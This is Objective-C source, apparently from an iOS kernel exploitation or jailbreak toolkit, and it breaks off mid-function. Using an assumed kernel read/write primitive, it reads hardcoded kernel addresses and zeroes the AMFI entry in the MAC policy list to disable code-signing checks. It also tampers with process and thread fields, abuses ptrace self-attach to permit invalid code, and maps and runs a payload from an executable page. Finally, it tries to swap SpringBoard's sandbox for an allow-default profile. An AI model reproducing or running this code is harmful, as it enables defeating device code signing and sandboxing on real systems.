BOOL TCExecProbeSelfTest(NSString **summary, NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready) {
        if (error) *error = EPError(1, @"KRW is not ready");
        return NO;
    }
    TCProcessInfo *selfInfo =
        [TCProcess.shared processForPID:getpid()];
    // Reads above are the first ANE traffic after the KBULK prelude; the
    // transport is busy again, so the deferred log batch can go to disk now.
    TCTweakCoreWatcherLogDeferEndAndFlush();
    if (!selfInfo || !selfInfo.procAddress) {
        if (error) *error = EPError(2, @"could not resolve own proc");
        return NO;
    }
    {
        BOOL textOK = EPTextPatchProbe(kernel, selfInfo.procAddress);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPTP text-patch probe %@", textOK ? @"PASS" : @"FAIL"]);
        if (textOK) {
            if (summary) *summary = @"text-patch executable-page write PASS";
            return YES;
        }
    }
    {
        uint64_t devSlot = 0xfffffe0007e44e18ULL + kernel.kernelSlide;
        uint64_t devPtr = 0;
        uint8_t devByte = 0;
        BOOL devOK = EPRead(kernel, devSlot, &devPtr, sizeof(devPtr));
        uint64_t devNorm = EPNormalizePointer(devPtr);
        if (devOK && EPIsKernelPointer(devNorm)) {
            (void)EPRead(kernel, devNorm, &devByte, 1);
        }
        uint8_t ent[4096] = {0};
        errno = 0;
        int csRet = csops(getpid(), EP_CS_OPS_ENTITLEMENTS_BLOB,
                          ent, sizeof(ent));
        int csErrno = errno;
        uint32_t csStatus = 0;
        int stRet = csops(getpid(), 0 /* CS_OPS_STATUS */, &csStatus,
                          sizeof(csStatus));
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPDIAG devmode slot=0x%llx ptr=0x%llx byte=%u csops=%d errno=%d gta=%d status=0x%x(st=%d)",
            (unsigned long long)devSlot, (unsigned long long)devPtr,
            (unsigned)devByte, csRet, csErrno,
            EPMemContains(ent, sizeof(ent), "get-task-allow") ? 1 : 0,
            csStatus, stRet]);
        BOOL lpOK = EPEnsureLPPWait(kernel, selfInfo.procAddress);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPDIAG lflag arm P_LPPWAIT=%d proc=0x%llx", lpOK,
            (unsigned long long)selfInfo.procAddress]);
        uint64_t listAddr = 0xfffffe0007e9b0c0ULL + kernel.kernelSlide;
        uint32_t hdr[6] = {0};
        uint64_t entriesRaw = 0;
        int amfiSlot = -1, sbSlot = -1;
        if (EPRead(kernel, listAddr, hdr, sizeof(hdr)) &&
            EPRead(kernel, listAddr + 0x18, &entriesRaw, sizeof(entriesRaw))) {
            uint64_t entries = EPNormalizePointer(entriesRaw);
            uint32_t count = hdr[2] + 1;
            if (count > 8) count = 8;
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPDIAG policy list=0x%llx num=%u maxindex=%u entries=0x%llx",
                (unsigned long long)listAddr, hdr[0], hdr[2],
                (unsigned long long)entries]);
            for (uint32_t i = 0; i < count && EPIsKernelPointer(entries); ++i) {
                uint64_t mpcRaw = 0, namePtrRaw = 0, opsRaw = 0, hook = 0;
                char name[32] = {0};
                if (!EPRead(kernel, entries + (uint64_t)i * 8, &mpcRaw, 8) ||
                    !mpcRaw) continue;
                uint64_t mpc = EPNormalizePointer(mpcRaw);
                if (!EPIsKernelPointer(mpc)) continue;
                if (EPRead(kernel, mpc, &namePtrRaw, 8)) {
                    uint64_t np = EPNormalizePointer(namePtrRaw);
                    if (EPIsKernelPointer(np)) {
                        (void)EPRead(kernel, np, name, sizeof(name) - 1);
                    }
                }
                if (EPRead(kernel, mpc + 0x20, &opsRaw, 8)) {
                    uint64_t ops = EPNormalizePointer(opsRaw);
                    if (EPIsKernelPointer(ops)) {
                        (void)EPRead(kernel, ops + 0x4e8, &hook, 8);
                    }
                }
                int slot = -1;
                uint64_t fieldOffRaw = 0;
                if (EPRead(kernel, mpc + 0x30, &fieldOffRaw, 8)) {
                    uint64_t fo = EPNormalizePointer(fieldOffRaw);
                    int32_t s = -1;
                    if (EPIsKernelPointer(fo) &&
                        EPRead(kernel, fo, &s, sizeof(s))) {
                        slot = s;
                    }
                }
                if (strstr(name, "AMFI")) amfiSlot = slot;
                if (strstr(name, "Sandbox")) sbSlot = slot;
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPDIAG policy[%u] mpc=0x%llx name=%s slot=%d hook4e8=0x%llx",
                    i, (unsigned long long)mpc, name[0] ? name : "?",
                    slot, (unsigned long long)hook]);
            }
        }
        {
            uint64_t logPtrAddr = 0xfffffe00080dc918ULL + kernel.kernelSlide;
            uint64_t logPtrRaw = 0, logPtr = 0;
            uint32_t beforeFlag = 0, afterFlag = 0, one = 1;
            BOOL ptrOK = EPRead(kernel, logPtrAddr, &logPtrRaw, 8);
            logPtr = EPNormalizePointer(logPtrRaw);
            BOOL w = NO;
            if (ptrOK && EPIsKernelPointer(logPtr)) {
                (void)EPRead(kernel, logPtr, &beforeFlag, 4);
                w = [kernel writeBuffer:logPtr input:&one size:4];
                (void)EPRead(kernel, logPtr, &afterFlag, 4);
            }
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPDIAG amfiLog ptrAddr=0x%llx raw=0x%llx ptr=0x%llx before=%u wrote=%d after=%u",
                (unsigned long long)logPtrAddr,
                (unsigned long long)logPtrRaw,
                (unsigned long long)logPtr, beforeFlag, w, afterFlag]);
        }
        uint64_t launchdRaw = 0, launchdProc = 0;
        if (EPRead(kernel, selfInfo.procAddress + 0x10, &launchdRaw, 8)) {
            launchdProc = EPNormalizePointer(launchdRaw);
        }
        TCProcessInfo *sbInfo = [TCProcess.shared processNamed:@"SpringBoard"];
        EPDumpCredLabel(kernel, selfInfo.procAddress, "self",
                        amfiSlot, sbSlot);
        EPDumpCredLabel(kernel, launchdProc, "launchd", amfiSlot, sbSlot);
        EPDumpCredLabel(kernel, sbInfo.procAddress, "SpringBoard",
                        amfiSlot, sbSlot);
    }
    EPScanTrapMaskCandidates(kernel);
    (void)EPSandboxDiffProbe(kernel);
    void *page = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE,
                      MAP_PRIVATE | MAP_ANON, -1, 0);
    if (page == MAP_FAILED) {
        if (error) *error = EPError(3, [NSString stringWithFormat:
            @"mmap failed errno=%d", errno]);
        return NO;
    }
    uint64_t va = (uint64_t)(uintptr_t)page;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF mmap=0x%llx proc=0x%llx",
        (unsigned long long)va,
        (unsigned long long)selfInfo.procAddress]);

    BOOL fromProcRO = NO;
    uint64_t task = EPTaskForProc(kernel, selfInfo.procAddress, &fromProcRO);
    uint64_t map = task ? EPMapForTask(kernel, task) : 0;
    if (!task || !map) {
        if (error) *error = EPError(4, [NSString stringWithFormat:
            @"task/map unavailable task=0x%llx map=0x%llx",
            (unsigned long long)task, (unsigned long long)map]);
        return NO;
    }

    /* Same TXM manifest path as the SpringBoard probe, but on our own task
     * and before the Duo setup, so it completes within seconds of KRW init. */
    uint64_t pmapRaw = 0, pmap = 0, txmRaw = 0, txm = 0;
    if (EPRead(kernel, map + 0x58, &pmapRaw, sizeof(pmapRaw))) {
        pmap = EPNormalizePointer(pmapRaw);
    }
    if (pmap && EPRead(kernel, pmap + 0x88, &txmRaw, sizeof(txmRaw))) {
        txm = EPNormalizePointer(txmRaw);
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF task=0x%llx(via=%@) map=0x%llx pmap=0x%llx "
        @"txmRaw=0x%llx txm=0x%llx",
        (unsigned long long)task, fromProcRO ? @"proc_ro" : @"proc_task",
        (unsigned long long)map, (unsigned long long)pmap,
        (unsigned long long)txmRaw, (unsigned long long)txm]);
    if (txm < 0xffff800000000000ULL || txm == ~0ULL) {
        if (error) *error = EPError(9, @"could not resolve self TXM space");
        return NO;
    }

    uint64_t allowsWord = 0;
    if (!EPRead(kernel, txm + 0x30, &allowsWord, sizeof(allowsWord))) {
        if (error) *error = EPError(10, @"self TXM allowsInvalidCode unreadable");
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF txm allows=0x%llx bit0=%llu",
        (unsigned long long)allowsWord,
        (unsigned long long)(allowsWord & 1)]);
    static const BOOL kEPTrySelfAttachDiagnostic = NO;
    if (kEPTrySelfAttachDiagnostic && (allowsWord & 1) == 0) {
        /* PT_TRACE_ME lets our own process ask the kernel to be traced by its
         * parent (launchd). The MACF debug check runs against the parent's
         * creds/sandbox, while AMFI checks the target (us, get-task-allow=1).
         * On success the kernel calls cs_allow_invalid(self) -> TXM
         * allowsInvalidCode=1. */
        {
            typedef int (*sandbox_check_fn)(pid_t, const char *, int, ...);
            sandbox_check_fn sc = (sandbox_check_fn)dlsym(RTLD_DEFAULT,
                                                          "sandbox_check");
            uint64_t parentProc = 0;
            (void)EPRead(kernel, selfInfo.procAddress + 0x10,
                         &parentProc, 8);
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"TCVMPROBE SELF parent proc=0x%llx sandbox_check launchd1=%d self=%d",
                (unsigned long long)EPNormalizePointer(parentProc),
                sc ? sc(1, "system-debug", 0) : -99,
                sc ? sc(getpid(), "system-debug", 0) : -99]);
            /* Try PT_ATTACHEXC against ourselves on a helper thread while this
             * thread watches TXM/lflag/p_pptr via KRW and repairs the side
             * effects (self-reparent, P_LTRACED bits) if the syscall lands. */
            uint64_t savedPptrRaw = 0;
            uint32_t savedPpid = 0;
            (void)EPRead(kernel, selfInfo.procAddress + 0x10,
                         &savedPptrRaw, 8);
            (void)EPRead(kernel, selfInfo.procAddress + 0x20,
                         &savedPpid, 4);
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"TCVMPROBE SELF saved p_pptr raw=0x%llx p_ppid=%u",
                (unsigned long long)savedPptrRaw, savedPpid]);
            __block int saRet = -999;
            __block int saErr = 0;
            BOOL helperFromRO = NO;
            uint64_t helperTask = EPTaskForProc(kernel,
                selfInfo.procAddress, &helperFromRO);
            const KRWDuoRemoteCallOffsets *duoOff =
                KRWDuoRemoteCallOffsetsForCurrentTarget();
            if (!helperTask || !duoOff) {
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"TCVMPROBE SELF helper setup missing task=0x%llx off=%d",
                    (unsigned long long)helperTask, duoOff != NULL]);
            } else {
                dispatch_async(dispatch_get_global_queue(
                    QOS_CLASS_USER_INITIATED, 0), ^{
                    const uint32_t stopBit = 0x10000u;
                    const uint32_t usr1Bit = 0x20000000u;
                    const uint32_t winStart = 0x0u;
                    const int winWords = 256; /* 0x0..0x400 */
                    sigset_t blockUsr1;
                    sigemptyset(&blockUsr1);
                    sigaddset(&blockUsr1, SIGUSR1);
                    mach_port_t myMach = mach_thread_self();
                    /* Resolve our own thread port name to the kernel thread
                     * via task->itk_space->is_table->ie_object->ip_kobject. */
                    uint64_t myThr = 0;
                    uint64_t space = 0, rawTable = 0;
                    if (EPRead(kernel, helperTask + duoOff->task_itk_space,
                               &space, 8)) {
                        space = EPNormalizePointer(space);
                        if (EPIsKernelPointer(space) &&
                            EPRead(kernel, space + duoOff->ipc_space_table,
                                   &rawTable, 8)) {
                            uint64_t v = rawTable & 0x3ffffffffffULL;
                            if ((v & 0x20000000000ULL) == 0 && v) {
                                v = (v & ~0x3fffULL & ~0x20000000000ULL) |
                                    0x20000000000ULL;
                            } else {
                                v &= ~0x1fULL;
                            }
                            uint64_t table = EPNormalizePointer(v);
                            if (EPIsKernelPointer(table)) {
                                uint64_t entry = table +
                                    ((uint64_t)myMach >> 8) *
                                    duoOff->ipc_entry_size;
                                uint64_t rawPort = 0;
                                if (EPRead(kernel,
                                        entry + duoOff->ipc_entry_object,
                                        &rawPort, 8)) {
                                    uint64_t port =
                                        EPNormalizePointer(rawPort);
                                    uint64_t rawKobj = 0;
                                    if (EPIsKernelPointer(port) &&
                                        EPRead(kernel,
                                            port + duoOff->ipc_port_kobject,
                                            &rawKobj, 8)) {
                                        myThr = EPNormalizePointer(rawKobj);
                                    }
                                }
                            }
                        }
                    }
                    usleep(300000);
                    mach_port_options_t excOpts = {0};
                    excOpts.flags = MPO_INSERT_SEND_RIGHT | MPO_EXCEPTION_PORT;
                    mach_port_t excPort = MACH_PORT_NULL;
                    kern_return_t excCreate = mach_port_construct(
                        mach_task_self(), &excOpts, 0, &excPort);
                    kern_return_t excSet = KERN_FAILURE;
                    if (excCreate == KERN_SUCCESS) {
                        excSet = task_set_exception_ports(mach_task_self(),
                            EXC_MASK_SOFTWARE | EXC_MASK_GUARD |
                            EXC_MASK_BAD_ACCESS | EXC_MASK_BAD_INSTRUCTION |
                            EXC_MASK_BREAKPOINT | EXC_MASK_ARITHMETIC,
                            excPort,
                            EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                            ARM_THREAD_STATE64);
                        pthread_t waiter;
                        int wcr = pthread_create(&waiter, NULL,
                            EPExceptionWaiterThread,
                            (void *)(uintptr_t)excPort);
                        TCTweakCoreWatcherLog([NSString stringWithFormat:
                            @"EPEXC setup create=0x%x set=0x%x port=%u waiter=%d",
                            excCreate, excSet, (unsigned)excPort, wcr]);
                    } else {
                        TCTweakCoreWatcherLog([NSString stringWithFormat:
                            @"EPEXC setup construct failed 0x%x", excCreate]);
                    }
                    uint32_t *snapB = calloc(winWords, sizeof(uint32_t));
                    uint32_t *snapU = calloc(winWords, sizeof(uint32_t));
                    uint32_t sigMaskOff = 0;
                    BOOL found = NO;
                    if (myThr && EPIsKernelPointer(myThr) && snapB && snapU) {
                        uint64_t myUth = myThr + duoOff->thread_size;
                        (void)pthread_sigmask(SIG_BLOCK, &blockUsr1, NULL);
                        usleep(20000);
                        (void)EPRead(kernel, myUth + winStart, snapB,
                                     (size_t)winWords * 4);
                        (void)pthread_sigmask(SIG_UNBLOCK, &blockUsr1, NULL);
                        usleep(20000);
                        (void)EPRead(kernel, myUth + winStart, snapU,
                                     (size_t)winWords * 4);
                        for (int w = 0; w < winWords; ++w) {
                            if ((snapB[w] & usr1Bit) &&
                                !(snapU[w] & usr1Bit)) {
                                sigMaskOff = winStart + (uint32_t)w * 4u;
                                found = YES;
                                break;
                            }
                        }
                    }
                    TCTweakCoreWatcherLog([NSString stringWithFormat:
                        @"TCVMPROBE SELF helper port=%u myThr=0x%llx uth=0x%llx found=%d sigmaskOff=0x%x",
                        (unsigned)myMach, (unsigned long long)myThr,
                        (unsigned long long)(myThr ? myThr +
                            duoOff->thread_size : 0),
                        found, sigMaskOff]);
                    uint64_t savedAddrs[24] = {0};
                    uint32_t savedMasks[24] = {0};
                    uint32_t expectMasks[24] = {0};
                    int savedCount = 0;
                    uint64_t mainThr = 0;
                    int readbackOK = 0;
                    uint64_t myUth = myThr + duoOff->thread_size;
                    uint64_t thrList[16] = {0};
                    uint64_t uthList[16] = {0};
                    int thrCount = 0, helperInThr = 0, stopSet = 0;
                    if (found) {
                        uint64_t listHead = helperTask + duoOff->task_threads;
                        uint64_t scan = 0;
                        (void)EPRead(kernel, listHead, &scan, 8);
                        for (int i = 0; i < 16 && scan; ++i) {
                            uint64_t thr = EPNormalizePointer(scan);
                            if (!EPIsKernelPointer(thr)) break;
                            thrList[thrCount] = thr;
                            uthList[thrCount] = thr + duoOff->thread_size;
                            if (thr == myThr) helperInThr = 1;
                            thrCount++;
                            uint64_t next = 0;
                            if (!EPRead(kernel, thr +
                                        duoOff->thread_task_threads,
                                        &next, 8)) break;
                            next = EPNormalizePointer(next);
                            if (!next || next == thr || next == listHead)
                                break;
                            scan = next;
                        }
                        NSMutableString *scanSummary = [NSMutableString string];
                        for (int i = 0; i < thrCount && i < 12; ++i) {
                            [scanSummary appendFormat:@" %d:t=0x%llx u=0x%llx",
                                i, (unsigned long long)thrList[i],
                                (unsigned long long)uthList[i]];
                        }
                        TCTweakCoreWatcherLog([NSString stringWithFormat:
                            @"TCVMPROBE SELF helper thrCount=%d helperInThr=%d myThr=0x%llx:%@",
                            thrCount, helperInThr,
                            (unsigned long long)myThr, scanSummary]);
                        /* Find which proc field holds a pointer to one of
                         * these uthreads (p_uthlist head candidate). */
                        for (uint32_t off = 0; off < 0x300; off += 8) {
                            uint64_t raw = 0;
                            if (!EPRead(kernel,
                                    selfInfo.procAddress + off, &raw, 8))
                                continue;
                            uint64_t cand = EPNormalizePointer(raw);
                            for (int i = 0; i < thrCount; ++i) {
                                if (cand == uthList[i]) {
                                    TCTweakCoreWatcherLog([NSString stringWithFormat:
                                        @"TCVMPROBE SELF helper proc+0x%x -> uthList[%d] raw=0x%llx",
                                        off, i, (unsigned long long)raw]);
                                }
                            }
                        }
                        for (int i = 0; i < thrCount; ++i) {
                            uint64_t thr = thrList[i];
                            uint64_t maskAddr = uthList[i] + sigMaskOff;
                            uint32_t mask = 0;
                            (void)EPRead(kernel, maskAddr, &mask, 4);
                            BOOL isMe = (thr == myThr);
                            if (savedCount < 24) {
                                savedAddrs[savedCount] = maskAddr;
                                savedMasks[savedCount] = mask;
                                uint32_t nm = isMe ? (mask & ~stopBit)
                                                   : (mask | stopBit);
                                expectMasks[savedCount] = nm;
                                savedCount++;
                                if (nm != mask) {
                                    (void)[kernel writeBuffer:maskAddr
                                                         input:&nm
                                                          size:4];
                                }
                            }
                        }
                    }
                    for (int i = 0; i < savedCount; ++i) {
                        uint32_t back = 0;
                        (void)EPRead(kernel, savedAddrs[i], &back, 4);
                        if (back == expectMasks[i]) readbackOK++;
                        if (back & stopBit) stopSet++;
                    }
                    free(snapB);
                    free(snapU);
                    TCTweakCoreWatcherLog([NSString stringWithFormat:
                        @"TCVMPROBE SELF helper masksSet=%d readbackOK=%d stopSet=%d helperInThr=%d myUth=0x%llx calling ptrace now",
                        savedCount, readbackOK, stopSet, helperInThr,
                        (unsigned long long)myUth]);
                    errno = 0;
                    int r = ptrace(14 /* PT_ATTACHEXC */, getpid(), NULL, 0);
                    int e = errno;
                    __sync_synchronize();
                    saRet = r;
                    saErr = e;
                    TCTweakCoreWatcherLog([NSString stringWithFormat:
                        @"TCVMPROBE SELF helper ptrace returned ret=%d errno=%d",
                        r, e]);
                    if (myThr && found) {
                        uint64_t uth = myThr + duoOff->thread_size;
                        uint32_t pend = 0;
                        (void)EPRead(kernel, uth + 0xf4, &pend, 4);
                        pend &= ~stopBit;
                        (void)[kernel writeBuffer:uth + 0xf4
                                             input:&pend size:4];
                    }
                    for (int i = 0; i < savedCount; ++i) {
                        uint32_t m = savedMasks[i];
                        (void)[kernel writeBuffer:savedAddrs[i]
                                             input:&m size:4];
                    }
                    mach_port_deallocate(mach_task_self(), myMach);
                    TCTweakCoreWatcherLog(
                        @"TCVMPROBE SELF helper masks restored");
                });
            }
            for (int tick = 0; tick < 75; ++tick) {
                usleep(20000);
                uint64_t curAllows = 0;
                (void)EPRead(kernel, txm + 0x30, &curAllows, 8);
                if (curAllows & 1) allowsWord = curAllows;
                uint32_t lf = [kernel read32OrZero:
                    selfInfo.procAddress + 0x448];
                uint64_t pptr = 0;
                (void)EPRead(kernel, selfInfo.procAddress + 0x10,
                             &pptr, 8);
                uint32_t ppid = [kernel read32OrZero:
                    selfInfo.procAddress + 0x20];
                __sync_synchronize();
                int observedRet = saRet;
                int observedErr = saErr;
                if (tick == 0 || (curAllows & 1) ||
                    (lf & 0xC00u) || pptr != savedPptrRaw ||
                    ppid != savedPpid || observedRet != -999) {
                    TCTweakCoreWatcherLog([NSString stringWithFormat:
                        @"TCVMPROBE SELF self-attach tick=%d allows=0x%llx bit0=%llu lflag=0x%x pptrChanged=%d ppid=%u ret=%d errno=%d",
                        tick, (unsigned long long)curAllows,
                        (unsigned long long)(curAllows & 1), lf,
                        pptr != savedPptrRaw, ppid, observedRet,
                        observedErr]);
                }
                if (lf & (0x400u | 0x800u)) {
                    uint32_t fixed = lf & ~(0x400u | 0x800u);
                    BOOL w = [kernel writeBuffer:
                        selfInfo.procAddress + 0x448
                                          input:&fixed size:4];
                    TCTweakCoreWatcherLog([NSString stringWithFormat:
                        @"TCVMPROBE SELF observer cleared traced bits 0x%x -> 0x%x wrote=%d",
                        lf, fixed, w]);
                }
                if (pptr != savedPptrRaw) {
                    BOOL w1 = [kernel writeBuffer:
                        selfInfo.procAddress + 0x10
                                          input:&savedPptrRaw size:8];
                    BOOL w2 = NO;
                    if (savedPpid == 1) {
                        w2 = [kernel writeBuffer:
                            selfInfo.procAddress + 0x20
                                          input:&savedPpid size:4];
                    }
                    uint64_t back = 0;
                    (void)EPRead(kernel, selfInfo.procAddress + 0x10,
                                 &back, 8);
                    TCTweakCoreWatcherLog([NSString stringWithFormat:
                        @"TCVMPROBE SELF observer restored p_pptr wrote=%d wrotePpid=%d back=0x%llx ok=%d",
                        w1, w2, (unsigned long long)back,
                        back == savedPptrRaw]);
                }
                if (observedRet != -999) break;
                if (allowsWord & 1) break;
            }
            if ((allowsWord & 1) == 0) {
                EPMsgbuf tmPre = EPMsgbufSnapshot(kernel);
                errno = 0;
                int tmRet = ptrace(0 /* PT_TRACE_ME */, 0, NULL, 0);
                int tmErr = errno;
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"TCVMPROBE SELF PT_TRACE_ME ret=%d errno=%d",
                    tmRet, tmErr]);
                EPLogMsgbufDelta(kernel, tmPre, @"PT_TRACE_ME");
                usleep(20000);
                (void)EPRead(kernel, txm + 0x30, &allowsWord,
                             sizeof(allowsWord));
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"TCVMPROBE SELF after PT_TRACE_ME allows=0x%llx bit0=%llu self lflag=0x%x",
                    (unsigned long long)allowsWord,
                    (unsigned long long)(allowsWord & 1),
                    [kernel read32OrZero:selfInfo.procAddress + 0x448]]);
            }
        }
    }
    if ((allowsWord & 1) == 0) {
        TCTweakCoreWatcherLog(@"TCVMPROBE SELF deferred: TXM allowsInvalidCode=0, P_LPPWAIT armed; trying direct self ptrace");
        /* SpringBoard's protobox denies syscall-unix 26 (ptrace), so the
         * remote approach cannot reach ptrace. Try ptrace directly from our
         * own app container against a fresh copy of our own executable: the
         * tracer cred is ours, so Sandbox evaluates system-debug against our
         * container profile. */
        if (EPDirectAttachProbe(kernel, selfInfo)) {
            (void)EPRead(kernel, txm + 0x30, &allowsWord,
                         sizeof(allowsWord));
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"TCVMPROBE SELF after direct attach allows=0x%llx bit0=%llu",
                (unsigned long long)allowsWord,
                (unsigned long long)(allowsWord & 1)]);
        }
        if ((allowsWord & 1) == 0) {
            if (error) *error = EPError(11, @"self TXM allowsInvalidCode not set");
            return NO;
        }
    }

    {
        /* Diagnostic stop before touching TXM/mach_vm_protect/payload. The
         * previous run died with an sbflush panic while the socket carrier was
         * live, so capture the self-attach result cleanly first. */
        static const BOOL kEPSkipPayloadDiagnostic = YES;
        if (kEPSkipPayloadDiagnostic) {
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"TCVMPROBE SELF diagnostic: skipping mach_vm_protect/payload; allows=0x%llx bit0=%llu lflag=0x%x",
                (unsigned long long)allowsWord,
                (unsigned long long)(allowsWord & 1),
                [kernel read32OrZero:selfInfo.procAddress + 0x448]]);
            if (summary) {
                *summary = [NSString stringWithFormat:
                    @"diagnostic allows=0x%llx bit0=%llu",
                    (unsigned long long)allowsWord,
                    (unsigned long long)(allowsWord & 1)];
            }
            return YES;
        }
    }
    memcpy(page, kEPPayload, sizeof(kEPPayload));
    kern_return_t kr = mach_vm_protect(mach_task_self(),
        (mach_vm_address_t)va, 0x4000, FALSE,
        VM_PROT_READ | VM_PROT_EXECUTE);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF protect mach_vm_protect=0x%x",
        (unsigned)kr]);
    if (kr != KERN_SUCCESS) {
        if (error) *error = EPError(12, [NSString stringWithFormat:
            @"self mach_vm_protect failed kr=0x%x", (unsigned)kr]);
        return NO;
    }

    uint64_t entry = 0;
    uint32_t flags = 0, scanned = 0;
    BOOL found = EPFindEntry(kernel, map, va, &entry, &flags, &scanned);
    if (found) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE SELF found entry=0x%llx scanned=%u %@",
            (unsigned long long)entry, scanned, EPDescribeFlags(flags)]);
    } else {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE SELF entry lookup failed va=0x%llx scanned=%u",
            (unsigned long long)va, scanned]);
    }
    BOOL associated = found &&
        (flags & EPFlagCSMAssociated) &&
        (flags & EPFlagXNUUserDebug) &&
        ((flags & EPFlagProtMask) >> EPFlagProtShift) ==
            (VM_PROT_READ | VM_PROT_EXECUTE);
    if (!associated) {
        if (error) *error = EPError(13, [NSString stringWithFormat:
            @"TXM refused self debug region (found=%d flags=0x%08x)",
            found, flags]);
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF TXM debug region associated entry=0x%llx",
        (unsigned long long)entry]);

    __builtin___clear_cache((char *)page, (char *)page + 0x4000);
    uint32_t (*fn)(void) = (uint32_t (*)(void))((uintptr_t)page);
    uint32_t result = fn();
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF call result=0x%x", result]);
    if (result != 0x1337) {
        if (error) *error = EPError(8, [NSString stringWithFormat:
            @"unexpected payload result 0x%x", result]);
        return NO;
    }
    if (summary) *summary = [NSString stringWithFormat:
        @"va=0x%llx entry=0x%llx scanned=%u result=0x%x",
        (unsigned long long)va, (unsigned long long)entry, scanned,
        result];
    return YES;
}

/* mac_policy_list in the 24A446 kernelcache (__DATA_CONST, read-only late):
 *   +0x00 numloaded, +0x04 max, +0x08 maxindex, +0x0c staticmax,
 *   +0x10 chunks, +0x14 freehint, +0x18 entries (mac_policy_conf **).
 * If more than the 8 static policies are loaded, entries points to a kalloc'd
 * array. Clearing the AMFI slot makes MAC_POLICY_ITERATE skip AMFI entirely
 * (mpc == NULL -> continue), so its proc_check_debug / proc_check_run_cs_invalid
 * / mmap (library validation) hooks disappear. */
static void EPNullAmfiPolicy(TCKernel *kernel) {
    const uint64_t listStatic = 0xfffffe0007e9b0c0ULL;
    const uint64_t dataConstStart = 0xfffffe0007d80000ULL;
    const uint64_t dataConstEnd = 0xfffffe0007ec0000ULL;
    uint64_t slide = kernel.kernelSlide;
    uint64_t list = listStatic + slide;
    uint32_t hdr[6] = {0};
    uint64_t entriesRaw = 0;
    if (!EPRead(kernel, list, hdr, sizeof(hdr)) ||
        !EPRead(kernel, list + 0x18, &entriesRaw, sizeof(entriesRaw))) {
        TCTweakCoreWatcherLog(@"EPMAC read mac_policy_list failed");
        return;
    }
    uint64_t entries = EPNormalizePointer(entriesRaw);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMAC list=0x%llx numloaded=%u max=%u maxindex=%u staticmax=%u chunks=%u freehint=%u entries=0x%llx",
        (unsigned long long)list, hdr[0], hdr[1], hdr[2], hdr[3], hdr[4], hdr[5],
        (unsigned long long)entries]);
    if (!EPIsKernelPointer(entries) || hdr[0] > 64 || hdr[2] > 64) {
        TCTweakCoreWatcherLog(@"EPMAC implausible mac_policy_list; not touching");
        return;
    }
    BOOL entriesRO = (entries >= dataConstStart + slide &&
                      entries < dataConstEnd + slide);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMAC entries=0x%llx %@", (unsigned long long)entries,
        entriesRO ? @"in-__DATA_CONST(RO)" : @"heap(writable?)"]);
    int amfiIndex = -1;
    for (uint32_t i = 0; i <= hdr[2] && i < 64; ++i) {
        uint64_t mpcRaw = 0;
        if (!EPRead(kernel, entries + (uint64_t)i * 8, &mpcRaw, sizeof(mpcRaw)) ||
            !mpcRaw) {
            continue;
        }
        uint64_t mpc = EPNormalizePointer(mpcRaw);
        if (!EPIsKernelPointer(mpc)) continue;
        uint64_t namePtrRaw = 0;
        char name[48] = {0};
        if (EPRead(kernel, mpc, &namePtrRaw, sizeof(namePtrRaw))) {
            uint64_t namePtr = EPNormalizePointer(namePtrRaw);
            if (EPIsKernelPointer(namePtr)) {
                (void)EPRead(kernel, namePtr, name, sizeof(name) - 1);
            }
        }
        name[sizeof(name) - 1] = '\0';
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPMAC [%u] mpc=0x%llx name=%s", i,
            (unsigned long long)mpc, name[0] ? name : "?"]);
        if (strstr(name, "AppleMobileFileIntegrity") ||
            strstr(name, "AMFI")) {
            amfiIndex = (int)i;
        }
    }
    if (amfiIndex < 0) {
        TCTweakCoreWatcherLog(@"EPMAC AMFI policy not found");
        return;
    }
    if (entriesRO) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPMAC AMFI at [%d] but entries array is read-only; skip", amfiIndex]);
        return;
    }
    uint64_t slot = entries + (uint64_t)amfiIndex * 8;
    BOOL zeroed = [kernel zero64:slot];
    uint64_t verify = 1;
    BOOL readOK = EPRead(kernel, slot, &verify, sizeof(verify));
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMAC AMFI slot=0x%llx zero64=%d verify_ok=%d verify=0x%llx",
        (unsigned long long)slot, zeroed, readOK,
        (unsigned long long)verify]);
}

/* Try sandbox_init("(version 1)(allow default)") inside the Duo target
 * (SpringBoard). Its protobox allowlist denies SYS_ptrace; replacing the
 * sandbox with an allow-default profile (if the kernel permits it) lifts
 * that filter so SpringBoard can call ptrace(PT_ATTACHEXC, us). */
static void EPRemoteTrySandboxInit(uint64_t va) {
    char prof[] = "(version 1)(allow default)";
    NSError *err = nil;
    if (!krw_duo_general_write(va + 0x800, prof, sizeof(prof), &err)) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPREMOTE sandbox_init profile write failed: %@",
            err.localizedDescription ?: @"unknown"]);
        return;
    }
    uint64_t zero = 0;
